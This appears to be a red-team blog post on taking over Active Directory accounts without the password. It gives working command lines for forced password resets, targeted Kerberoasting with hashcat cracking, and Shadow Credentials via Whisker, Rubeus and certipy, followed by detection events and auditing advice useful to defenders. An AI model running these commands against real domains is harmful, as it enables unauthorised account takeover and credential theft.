---
title: "AD Account Takeover: Three Ways In Without the Password"
date: 2026-12-13
tags: [active-directory, acl-abuse, kerberos, shadow-credentials, kerberoasting]
summary: "Force Change Password, Targeted Kerberoasting and Shadow Credentials compared: what each one writes, what it costs you in noise, and the order I actually use them in."
draft: false
---

In Active Directory you usually do not need an account's password to take it
over. You just need the right rights on its object.

Misconfigured ACLs are everywhere in real environments: helpdesk groups that
can reset every user's password, service accounts with `GenericAll` over half
an OU, old delegations nobody remembers granting. BloodHound surfaces these as
edges like `GenericAll`, `GenericWrite`, `ForceChangePassword`, `WriteSPN` and
`AddKeyCredentialLink`.

Every one of those edges means the same thing: you can write to some attribute
on the target object. **Which attribute you can write decides which takeover
technique is available to you.** This post covers the three most common ones
and how they compare in practice.

## The three techniques at a glance

| | Force Change Password | Targeted Kerberoasting | Shadow Credentials |
| --- | --- | --- | --- |
| **Attribute written** | the password itself | `servicePrincipalName` | `msDS-KeyCredentialLink` |
| **Rights needed** | `User-Force-Change-Password` or `GenericAll` | `WriteSPN`, `GenericWrite` or `GenericAll` | `AddKeyCredentialLink`, `GenericWrite` or `GenericAll` |
| **Changes the real password?** | **Yes** | No | No |
| **Depends on password strength?** | No | **Yes**, it has to crack | No |
| **What you get** | the account, with a password you chose | the cleartext password, if it cracks | a TGT and the NT hash |
| **Noise** | Loudest | Moderate | Quietest |

## The order I use them in

1. **Shadow Credentials**
2. **Targeted Kerberoasting**
3. **Force Change Password**

Changing a user's password without knowing the original is the last thing I go
for, unless I have explicit authorisation to do it. It is the only one of the
three that breaks something for a real person, and that matters more than
convenience.

## Force Change Password

The blunt one. With the `User-Force-Change-Password` extended right, or
`GenericAll`, you set a new password without knowing the old one.

**Linux**

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u '<USER>' -p '<PASSWORD_OR_HASH>' set password '<TARGET_USER>' '<NEW_PASSWORD>'
```

**Windows, with PowerView**

```powershell
Set-DomainUserPassword -Identity <TARGET_USER> -AccountPassword $((ConvertTo-SecureString '<NEW_PASSWORD>' -AsPlainText -Force)) -Verbose
```

## Targeted Kerberoasting

This is a normal Kerberoasting attack with one extra step at the front.

Ordinarily you request a TGS for a service account and crack the portion
encrypted with that account's key offline. The catch is that you can only do
that for accounts that **have** an SPN. Targeted Kerberoasting removes the
catch: if you have write access to a target's `servicePrincipalName`, you write
an SPN onto an account that never had one, request the ticket, then clear the
SPN again.

It only works if the password is weak enough to crack, which is why it sits in
the middle of my list rather than the top.

One command handles the whole cycle: add the SPN, request the TGS, clear the
SPN.

```bash
targetedKerberoast.py -vv -d <DOMAIN> -u <USER> -p <PASSWORD> --request-user <TARGET_USER> --dc-ip <DC_IP>
```

Then crack it offline.

```bash
hashcat -m 13100 <HASH_FILE> <WORDLIST>
```

## Shadow Credentials

Write access to `msDS-KeyCredentialLink` lets you add **your own public key**
to the target account. No CA, no certificate chain: the DC trusts the key
purely because it is stored on that account's object. You then authenticate
with PKINIT, and the DC issues a TGT for the target.

The password never changes, and with a U2U request you also recover the
account's NT hash for Pass-the-Hash.

```powershell
.\Whisker.exe add /target:<TARGET>
.\Rubeus.exe asktgt /user:<TARGET> /certificate:<BASE64_PFX> /password:"<PFX_PASSWORD>" /domain:<DOMAIN> /dc:<DC_FQDN> /getcredentials /nowrap
```

```bash
certipy-ad shadow auto -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET>' -dc-ip '<DC_IP>'
```

Full write-up of the mechanism, including why PKINIT key trust works without a
CA and how the U2U trick recovers the hash, is in my notes:
[Shadow Credentials](/notes/shadow-credentials/).

## Noise and detection

**Force Change Password is the loudest.** Windows writes event **4724** every
time an account attempts to reset another account's password, and many SOCs
alert on resets of sensitive accounts. The bigger problem is operational: the
real user's password stops working, they call the helpdesk, and now there is a
human investigating you.

**Targeted Kerberoasting is quieter.** Modifying the SPN produces a **5136**
directory change event, but only if a SACL audits that attribute. The ticket
request shows up as **4769**. Defenders typically monitor for anomalous TGS
requests with RC4 encryption (`etype 0x17`). Requesting one ticket for one
account blends in far better than bulk roasting, but RC4 in an AES-only domain
still stands out.

**Shadow Credentials is also low noise, if attribute auditing is off.** When
defenders do audit it, it becomes a high-fidelity signal: Elastic ships a
prebuilt rule that alerts on 5136 events for modification of the
`msDS-KeyCredentialLink` attribute on a computer or user object. After that, a
PKINIT-based **4768** for an account that has never used certificates is
another clear indicator.

The pattern worth remembering: the techniques that avoid touching the
password are quieter by default, but they are quiet only because most
environments are not auditing the attributes they write to. Turn on auditing
for `msDS-KeyCredentialLink` and `servicePrincipalName` and the ranking
inverts.
